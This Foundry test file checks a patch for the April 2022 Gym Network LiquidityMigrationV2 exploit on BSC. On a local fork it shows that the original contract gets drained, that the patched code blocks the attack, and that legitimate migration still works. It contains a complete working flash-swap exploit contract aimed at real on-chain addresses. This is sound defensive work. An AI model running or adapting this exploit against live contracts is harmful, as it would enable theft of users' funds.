// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";
import "./../interface.sol";

// Patch verification for the Gym Network LiquidityMigrationV2 exploit (BSC, Apr 2022).
//
// The fix (patch/fix.diff): migrate() only accepts old WBNB/GYM LP up to a per-holder
// migrationAllowance that the owner records from the balances that existed before
// migration opened (setMigrationAllowances). The patched runtime in
// patch/runtime/<address>.hex is the patched source (patch/src/...) compiled with the
// on-chain contract's exact compiler settings; it is built by crypto-training's
// scripts/build-poc-patch.mjs and is the same code the EVM Playground runs in "Patched" mode.
//
// Run offline: _shared/run_poc.sh 2022-04-Gym_1_exp --match-path test/Gym_1_patch.sol -vv

interface ILiquidityMigrationV2Patched {
    function migrate(uint256 _lpTokens) external;
    function owner() external view returns (address);
    function migrationAllowance(address holder) external view returns (uint256);
    function setMigrationAllowances(address[] calldata holders, uint256[] calldata amounts) external;
}

address constant P_MIGRATION = 0x1BEfe6f3f0E8edd2D4D15Cae97BAEe01E51ea4A4;
IPancakeRouter constant P_ROUTER = IPancakeRouter(payable(0x10ED43C718714eb63d5aA57B78B54704E256024E));
IPancakePair constant P_WBNB_BUSD = IPancakePair(0x58F876857a02D6762E0101bb5C46A8c1ED44Dc16);
IPancakePair constant P_WBNB_GYM = IPancakePair(0x8dC058bA568f7D992c60DE3427e7d6FC014491dB);
IPancakePair constant P_WBNB_GYMNET = IPancakePair(0x627F27705c8C283194ee9A85709f7BD9E38A1663);
IWBNB constant P_WBNB = IWBNB(payable(0xbb4CdB9CBd36B01bD1cBaEBF2De08d9173bc095c));
IERC20 constant P_GYM = IERC20(0xE98D920370d87617eb11476B41BF4BE4C556F3f8);
IERC20 constant P_GYMNET = IERC20(0x3a0d9d7764FAE860A659eb96A500F1323b411e68);

/// The DeFiHackLabs attack from test/Gym_1_exp.sol (ContractTest.pancakeCall), moved into
/// its own contract so it can run against both versions. Profit goes to tx.origin, as there.
contract GymAttacker {
    constructor() {
        P_WBNB.approve(address(P_ROUTER), type(uint256).max);
        P_GYM.approve(address(P_ROUTER), type(uint256).max);
        P_GYMNET.approve(address(P_ROUTER), type(uint256).max);
        P_WBNB_GYM.approve(address(P_ROUTER), type(uint256).max);
        P_WBNB_GYM.approve(P_MIGRATION, type(uint256).max);
        P_WBNB_GYMNET.approve(address(P_ROUTER), type(uint256).max);
    }

    function run() external {
        P_WBNB_BUSD.swap(2400e18, 0, address(this), new bytes(1));
    }

    function pancakeCall(address, uint256 amount0, uint256, bytes calldata) public {
        address[] memory path = new address[](2);
        path[0] = address(P_WBNB);
        path[1] = address(P_GYM);
        P_ROUTER.swapExactTokensForTokensSupportingFeeOnTransferTokens(600e18, 0, path, address(this), type(uint32).max);
        P_ROUTER.addLiquidity(
            address(P_WBNB),
            address(P_GYM),
            P_WBNB.balanceOf(address(this)),
            P_GYMNET.balanceOf(P_MIGRATION),
            0,
            0,
            address(this),
            type(uint32).max
        );
        ILiquidityMigrationV2Patched(P_MIGRATION).migrate(P_WBNB_GYM.balanceOf(address(this)));
        P_ROUTER.removeLiquidityETHSupportingFeeOnTransferTokens(
            address(P_GYMNET), P_WBNB_GYMNET.balanceOf(address(this)), 0, 0, address(this), type(uint32).max
        );
        P_WBNB.deposit{value: address(this).balance}();
        path[0] = address(P_GYM);
        path[1] = address(P_WBNB);
        P_ROUTER.swapExactTokensForTokensSupportingFeeOnTransferTokens(
            P_GYM.balanceOf(address(this)), 0, path, address(this), type(uint32).max
        );
        path[0] = address(P_GYMNET);
        P_ROUTER.swapExactTokensForTokensSupportingFeeOnTransferTokens(
            P_GYMNET.balanceOf(address(this)), 0, path, address(this), type(uint32).max
        );
        P_WBNB.transfer(msg.sender, ((amount0 / 9975) * 10_000) + 10_000);
        P_WBNB.transfer(tx.origin, P_WBNB.balanceOf(address(this)));
    }

    receive() external payable {}
}

contract GymPatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0x1befe6f3f0e8edd2d4d15cae97baee01e51ea4a4.hex";
    ILiquidityMigrationV2Patched constant MIG = ILiquidityMigrationV2Patched(P_MIGRATION);

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8546", 16_798_806);
        vm.label(P_MIGRATION, "LiquidityMigrationV2");
    }

    function _applyPatch() internal {
        vm.etch(P_MIGRATION, vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    /// Control: on the original code the attack drains the migration contract's GYMNET.
    function test_vulnerable_exploitDrainsMigrationGymnet() public {
        uint256 gymnetBefore = P_GYMNET.balanceOf(P_MIGRATION);
        uint256 profitBefore = P_WBNB.balanceOf(tx.origin);
        GymAttacker attacker = new GymAttacker();
        attacker.run();
        uint256 profit = P_WBNB.balanceOf(tx.origin) - profitBefore;
        uint256 lost = gymnetBefore - P_GYMNET.balanceOf(P_MIGRATION);
        emit log_named_decimal_uint("vulnerable: attacker WBNB profit", profit, 18);
        emit log_named_decimal_uint("vulnerable: GYMNET lost by migration contract", lost, 18);
        assertGt(profit, 1_000 ether, "vulnerable contract should be drained");
        assertGt(lost, 1_000_000 ether, "GYMNET leaves the migration contract");
    }

    /// The patched contract: the same attack reverts and the GYMNET treasury stays put.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 gymnetBefore = P_GYMNET.balanceOf(P_MIGRATION);
        uint256 profitBefore = P_WBNB.balanceOf(tx.origin);
        uint256 busdPairWbnbBefore = P_WBNB.balanceOf(address(P_WBNB_BUSD));
        GymAttacker attacker = new GymAttacker();
        vm.expectRevert(bytes("LP not eligible for migration"));
        attacker.run();
        emit log_named_decimal_uint("patched: GYMNET held by migration contract", P_GYMNET.balanceOf(P_MIGRATION), 18);
        emit log_named_decimal_uint("patched: attacker WBNB profit", P_WBNB.balanceOf(tx.origin) - profitBefore, 18);
        assertEq(P_GYMNET.balanceOf(P_MIGRATION), gymnetBefore, "migration GYMNET untouched");
        assertEq(P_WBNB.balanceOf(tx.origin), profitBefore, "attacker gains nothing");
        assertEq(P_WBNB.balanceOf(address(P_WBNB_BUSD)), busdPairWbnbBefore, "flash swap rolled back");
        assertEq(MIG.migrationAllowance(address(attacker)), 0);
    }

    /// The patch keeps migration working: a holder of pre-existing old LP whose balance the
    /// owner recorded migrates it into WBNB/GYMNET LP, once, and only up to the allowance.
    function test_patched_recordedHolderCanMigrate() public {
        _applyPatch();
        address alice = makeAddr("alice");
        vm.deal(alice, 10 ether);

        // Alice holds old WBNB/GYM LP (bought GYM, added liquidity) before migration opens.
        vm.startPrank(alice);
        address[] memory path = new address[](2);
        path[0] = address(P_WBNB);
        path[1] = address(P_GYM);
        P_WBNB.deposit{value: 6 ether}();
        P_WBNB.approve(address(P_ROUTER), type(uint256).max);
        P_GYM.approve(address(P_ROUTER), type(uint256).max);
        P_ROUTER.swapExactTokensForTokensSupportingFeeOnTransferTokens(1 ether, 0, path, alice, type(uint32).max);
        P_ROUTER.addLiquidity(
            address(P_WBNB), address(P_GYM), 5 ether, P_GYM.balanceOf(alice), 0, 0, alice, type(uint32).max
        );
        vm.stopPrank();
        uint256 oldLp = P_WBNB_GYM.balanceOf(alice);
        assertGt(oldLp, 0, "alice holds old LP");

        // Only the owner may record allowances.
        address[] memory holders = new address[](1);
        uint256[] memory amounts = new uint256[](1);
        holders[0] = alice;
        amounts[0] = oldLp;
        vm.prank(alice);
        vm.expectRevert(bytes("Ownable: caller is not the owner"));
        MIG.setMigrationAllowances(holders, amounts);
        vm.prank(MIG.owner());
        MIG.setMigrationAllowances(holders, amounts);
        assertEq(MIG.migrationAllowance(alice), oldLp);

        uint256 gymnetBefore = P_GYMNET.balanceOf(P_MIGRATION);
        vm.startPrank(alice);
        P_WBNB_GYM.approve(P_MIGRATION, type(uint256).max);
        MIG.migrate(oldLp);
        vm.stopPrank();

        uint256 newLp = P_WBNB_GYMNET.balanceOf(alice);
        emit log_named_decimal_uint("patched: old LP migrated", oldLp, 18);
        emit log_named_decimal_uint("patched: new WBNB/GYMNET LP received", newLp, 18);
        emit log_named_decimal_uint("patched: GYMNET paid in by the contract", gymnetBefore - P_GYMNET.balanceOf(P_MIGRATION), 18);
        assertEq(P_WBNB_GYM.balanceOf(alice), 0, "old LP consumed");
        assertGt(newLp, 0, "alice receives new LP");
        assertLt(P_GYMNET.balanceOf(P_MIGRATION), gymnetBefore, "contract supplies the GYMNET side");
        assertEq(MIG.migrationAllowance(alice), 0, "allowance used up");

        // Allowance is spent: migrating more old LP is refused.
        deal(address(P_WBNB_GYM), alice, 1 ether);
        vm.prank(alice);
        vm.expectRevert(bytes("LP not eligible for migration"));
        MIG.migrate(1 ether);
    }
}
